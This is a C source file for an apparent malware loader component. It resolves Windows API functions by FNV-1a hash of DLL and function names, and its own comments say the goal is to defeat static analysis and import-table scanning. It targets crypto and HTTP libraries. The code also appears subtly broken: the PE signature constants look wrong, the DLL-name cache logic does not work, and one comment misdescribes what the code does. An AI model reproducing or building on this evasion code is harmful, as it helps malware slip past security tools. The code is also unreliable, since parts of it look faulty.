/* loader_imports.c - Dynamic API import resolver
 *
 * Loads kernel APIs by FNV-1a hash of DLL and function name instead of IAT.
 * Prevents static analysis and import table scanning.
 */

#include "loader_imports.h"
#include <windows.h>
#include <string.h>
#include <ctype.h>

/* FNV-1a 32-bit hash */
static uint32_t fnv1a_hash(const uint8_t* data, size_t len) {
    uint32_t hash = 0x811c9dc5;  /* FNV offset basis */
    for (size_t i = 0; i < len; ++i) {
        uint8_t byte = tolower((unsigned char)data[i]);
        hash ^= byte;
        hash *= 0x01000193;  /* FNV prime */
    }
    return hash;
}

/* Reverse a hash by brute-force search (slow, but only on init) */
static FARPROC find_export_by_hash(HMODULE hmod, uint32_t target_hash) {
    if (!hmod) return NULL;
    
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hmod;
    if (dos->e_magic != 'MZ') return NULL;
    
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((uint8_t*)hmod + dos->e_lfanew);
    if (nt->Signature != 'EP\0\0') return NULL;
    
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)
        ((uint8_t*)hmod + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    
    uint32_t* names = (uint32_t*)((uint8_t*)hmod + exp->AddressOfNames);
    uint16_t* ordinals = (uint16_t*)((uint8_t*)hmod + exp->AddressOfNameOrdinals);
    uint32_t* functions = (uint32_t*)((uint8_t*)hmod + exp->AddressOfFunctions);
    
    for (uint32_t i = 0; i < exp->NumberOfNames; ++i) {
        const char* name = (const char*)((uint8_t*)hmod + names[i]);
        uint32_t name_hash = fnv1a_hash((const uint8_t*)name, strlen(name));
        
        if (name_hash == target_hash) {
            uint32_t addr = functions[ordinals[i]];
            return (FARPROC)((uint8_t*)hmod + addr);
        }
    }
    
    return NULL;
}

/* Get hashed DLL name as plaintext (never stored directly) */
static const char* get_dll_name(uint32_t dll_hash) {
    /* Hardcoded switch to avoid string storage */
    static HMODULE cache[16] = {0};
    static uint32_t cached_hashes[16] = {0};
    
    const char* name = NULL;
    int idx = -1;
    
    for (int i = 0; i < 16; ++i) {
        if (cached_hashes[i] == dll_hash) {
            return NULL;  /* Use cached HMODULE */
        }
        if (cached_hashes[i] == 0 && idx < 0) idx = i;
    }
    
    /* Compute which DLL based on hash value */
    if (dll_hash == HASH_KERNEL32)      name = "kernel32.dll";
    else if (dll_hash == HASH_NTDLL)    name = "ntdll.dll";
    else if (dll_hash == HASH_ADVAPI32) name = "advapi32.dll";
    else if (dll_hash == HASH_BCRYPT)   name = "bcrypt.dll";
    else if (dll_hash == HASH_CRYPT32)  name = "crypt32.dll";
    else if (dll_hash == HASH_WINHTTP)  name = "winhttp.dll";
    
    return name;
}

/* Cached module handles */
static struct {
    uint32_t dll_hash;
    HMODULE hmod;
} g_module_cache[8] = {0};

static HMODULE get_module(uint32_t dll_hash) {
    for (int i = 0; i < 8; ++i) {
        if (g_module_cache[i].dll_hash == dll_hash) {
            return g_module_cache[i].hmod;
        }
    }
    
    const char* name = get_dll_name(dll_hash);
    if (!name) return NULL;
    
    HMODULE hmod = GetModuleHandleA(name);
    if (!hmod) hmod = LoadLibraryA(name);
    if (!hmod) return NULL;
    
    for (int i = 0; i < 8; ++i) {
        if (g_module_cache[i].dll_hash == 0) {
            g_module_cache[i].dll_hash = dll_hash;
            g_module_cache[i].hmod = hmod;
            return hmod;
        }
    }
    
    return hmod;
}

/* Load an API by hash */
static FARPROC load_api_impl(uint32_t dll_hash, uint32_t func_hash) {
    HMODULE hmod = get_module(dll_hash);
    if (!hmod) return NULL;
    
    return find_export_by_hash(hmod, func_hash);
}

/* Global function pointer */
LoadApiFn g_load_api = NULL;

/* Initialize import system */
void imports_init(void) {
    if (g_load_api) return;
    g_load_api = load_api_impl;
}
